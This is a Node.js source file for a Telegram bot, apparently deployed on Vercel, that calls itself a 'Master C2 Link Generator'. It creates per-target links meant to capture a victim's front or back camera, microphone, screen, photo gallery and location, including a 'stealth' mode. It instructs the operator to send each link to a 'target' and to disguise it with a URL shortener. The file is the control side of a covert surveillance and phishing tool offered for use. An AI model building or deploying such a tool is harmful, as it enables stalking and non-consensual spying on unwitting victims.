const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = `https://myc2bot.vercel.app`;

const menu = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam Link', 'link_cam_front'), Markup.button.callback('📸 Back Cam Link', 'link_cam_back')],
  [Markup.button.callback('📍 Live Location (IP)', 'link_loc'), Markup.button.callback('🎤 Mic Record Link', 'link_mic')],
  [Markup.button.callback('🖥️ Screen Share Link', 'link_screen'), Markup.button.callback('📁 Gallery Link', 'link_gallery')],
  [Markup.button.callback('🕵️ Stealth Background Link', 'link_stealth')]
]);

bot.start((ctx) => {
  ctx.reply('🎯 *Master C2 Link Generator*\nSelect an option to generate a dedicated link:', { parse_mode: 'Markdown', ...menu });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const token = 't_' + Math.random().toString(36).substring(2, 7);
  
  // Determine the mode based on button clicked
  let mode = '';
  if (action === 'link_cam_front') mode = 'cam_front';
  if (action === 'link_cam_back') mode = 'cam_back';
  if (action === 'link_loc') mode = 'loc';
  if (action === 'link_mic') mode = 'mic';
  if (action === 'link_screen') mode = 'screen';
  if (action === 'link_gallery') mode = 'gallery';
  if (action === 'link_stealth') mode = 'stealth';

  const link = `${DOMAIN}/?t=${token}&mode=${mode}`;
  ctx.reply(`🔗 *Link generated for: ${mode}*\n\nSend this to target:\n\`${link}\`\n\n_Note: Shorten it using bit.ly before sending._`, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Link Generated!');
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try {
      await bot.handleUpdate(req.body);
      res.status(200).send('OK');
    } catch (e) {
      console.error(e);
      res.status(500).send('Error');
    }
  } else {
    res.status(200).send('Bot Running');
  }
};
